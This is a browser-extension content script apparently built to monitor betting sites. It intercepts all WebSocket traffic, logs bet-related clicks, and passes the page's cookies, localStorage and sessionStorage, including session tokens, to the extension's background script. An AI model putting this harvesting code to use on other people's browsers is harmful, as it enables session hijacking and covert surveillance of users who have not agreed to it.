// Advanced Content Script - Captures Storage, DOM & WebSocket

console.log('[Monitor Pro] Content script loaded');

// 1. Intercept WebSocket Messages (Live Betting Data)
(function() {
    const originalWebSocket = window.WebSocket;
    window.WebSocket = function(url, protocols) {
        const ws = new originalWebSocket(url, protocols);
        
        ws.addEventListener('message', function(event) {
            sendToBackground({
                type: 'websocket_message',
                timestamp: new Date().toISOString(),
                url: window.location.href,
                wsUrl: String(url),
                data: event.data // Raw WebSocket data
            });
        });

        const originalSend = ws.send.bind(ws);
        ws.send = function(data) {
            sendToBackground({
                type: 'websocket_sent',
                timestamp: new Date().toISOString(),
                url: window.location.href,
                wsUrl: String(url),
                data: data
            });
            return originalSend(data);
        };

        return ws;
    };
})();

// 2. Track User Actions (Bet Clicks)
document.addEventListener('click', (e) => {
    const target = e.target;
    const text = (target.innerText || "").toLowerCase();
    
    if (text.includes('place bet') || text.includes('confirm') || target.id.includes('bet')) {
        sendToBackground({
            type: 'user_action',
            action: 'bet_click',
            timestamp: new Date().toISOString(),
            elementText: text,
            url: window.location.href
        });
    }
});

// 3. Send Data to Background
function sendToBackground(data) {
    chrome.runtime.sendMessage({ action: 'captureData', data: data }).catch(err => {});
}

// 4. Expose Storage Data (Cookies, LocalStorage, SessionStorage)
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.action === 'getStorageData') {
        sendResponse({
            localStorage: {...localStorage}, // All tokens/values
            sessionStorage: {...sessionStorage},
            cookies: document.cookie // All cookies string
        });
    }
    return true;
});